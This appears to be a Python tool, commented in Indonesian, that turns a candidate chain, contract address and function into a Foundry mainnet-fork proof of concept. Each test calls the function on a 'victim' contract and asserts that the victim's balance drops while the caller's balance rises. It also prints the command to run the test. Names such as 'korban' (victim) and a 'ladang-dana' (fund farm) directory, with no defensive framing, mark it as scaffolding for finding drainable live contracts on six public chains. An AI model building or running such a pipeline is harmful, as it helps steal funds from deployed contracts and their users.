#!/usr/bin/env python3
'''GENERATOR PoC FORGE: ubah kandidat (chain, alamat, fungsi) jadi uji fork yang mengukur selisih saldo.'''
import argparse, re, subprocess, sys
from pathlib import Path

RPC={1:"https://ethereum-rpc.publicnode.com",8453:"https://base-rpc.publicnode.com",42161:"https://arbitrum-one-rpc.publicnode.com",
     10:"https://optimism-rpc.publicnode.com",137:"https://polygon-bor-rpc.publicnode.com",56:"https://bsc-rpc.publicnode.com"}
D=Path("/root/ladang-dana/poc")

TPL='''// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";

interface IKorban { function __FN__() external payable; }

contract PoC___TAG__ is Test {
    address constant KORBAN = __ADDR__;
    address UJI = address(0xBEEF);

    function setUp() public { vm.createSelectFork("__RPC__"); }

    function test_oper() public {
        uint256 k0 = KORBAN.balance;
        uint256 u0 = UJI.balance;
        emit log_named_decimal_uint("saldo korban sebelum", k0, 18);
        vm.prank(UJI);
        IKorban(KORBAN).__FN____CALLARG__;
        uint256 k1 = KORBAN.balance;
        uint256 u1 = UJI.balance;
        emit log_named_decimal_uint("saldo korban sesudah", k1, 18);
        emit log_named_decimal_uint("saldo uji sesudah   ", u1, 18);
        assertLt(k1, k0, "saldo korban TIDAK turun");
        assertGt(u1, u0, "saldo uji TIDAK naik");
    }
}
'''

def main():
    ap=argparse.ArgumentParser()
    ap.add_argument("--chain",type=int,required=True); ap.add_argument("--addr",required=True)
    ap.add_argument("--fungsi",required=True); ap.add_argument("--arg",default=None)
    a=ap.parse_args()
    if a.chain not in RPC: print("chain tak didukung"); return 2
    fn=a.fungsi.split("(")[0]
    isi=a.fungsi[a.fungsi.find("(")+1:].strip(")")
    call_arg=f"({a.arg})" if isi else "()"
    tag=re.sub(r"[^0-9a-zA-Z]","",a.addr)[-8:]
    alamat=a.addr
    for exe in ("/root/.foundry/bin/cast","cast"):
        try:
            cek=subprocess.run([exe,"to-check-sum-address",a.addr],capture_output=True,text=True,timeout=20)
            if cek.returncode==0 and cek.stdout.strip().startswith("0x"):
                alamat=cek.stdout.strip(); break
        except Exception:
            continue
    D.mkdir(parents=True, exist_ok=True)
    f=D/f"PoC_{tag}.t.sol"
    isi_tpl = (TPL.replace("__FN__", fn).replace("__TAG__", tag).replace("__ADDR__", alamat)
                  .replace("__RPC__", RPC[a.chain]).replace("__CALLARG__", call_arg))
    f.write_text(isi_tpl)
    print("dibuat:", f)
    print(f"\njalanankan:\n  cd /root/ladang-dana/lab-fl && cp {f} test/ && timeout 300 forge test --match-path test/PoC_{tag}.t.sol -vv 2>&1 | tail -20")
    return 0

if __name__=="__main__": sys.exit(main())
